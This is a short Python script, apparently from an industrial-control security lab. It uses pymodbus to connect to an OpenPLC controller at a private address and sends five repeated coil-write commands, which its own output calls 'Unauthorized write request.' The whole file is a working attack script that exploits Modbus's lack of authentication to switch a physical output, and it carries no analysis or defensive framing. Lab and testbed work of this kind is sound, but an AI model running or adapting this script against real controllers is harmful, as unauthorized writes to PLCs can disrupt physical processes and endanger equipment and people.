from pymodbus.client import ModbusTcpClient
import time

client = ModbusTcpClient("192.168.50.10", port=502)

if client.connect():
    print("[+] Connected to OpenPLC")
    print("[*] Starting repeated Modbus write simulation")

    for i in range(5):
        result = client.write_coil(
            address=8,
            value=True,
            device_id=1
        )

        if result.isError():
            print(f"[-] Command {i+1} failed")
        else:
            print(f"[!] Unauthorized write request {i+1} sent")

        time.sleep(2)

    client.close()
    print("[+] Simulation complete")

else:
    print("[-] Connection failed")
